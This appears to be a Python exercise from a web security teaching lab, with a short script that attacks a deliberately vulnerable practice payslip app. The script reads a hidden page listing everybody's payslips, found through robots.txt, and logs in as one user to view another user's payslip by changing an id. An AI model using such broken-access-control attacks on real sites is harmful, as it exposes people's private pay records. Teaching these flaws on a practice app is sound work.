"""D4, part 1: see what isn't yours, on the payslip app in vulnerable.py. Only this practice app, on your own computer.

Try it:  py web_lab.py D4 attack
"""
from web_lab import Browser

# You're logged in as kim. Which id shows you the payslip of somebody else?
OTHER_ID = "302"

# You're not logged in at all. Which address shows everybody's payslips? No link leads there, but /robots.txt gives it away.
HIDDEN_PAGE = "/all-payslips"


def run(browser: Browser) -> None:
    print(browser.get(HIDDEN_PAGE)["text"])
    browser.post("/login", name="kim", password="tulip-7")
    print(browser.get("/payslip", id=OTHER_ID)["text"])
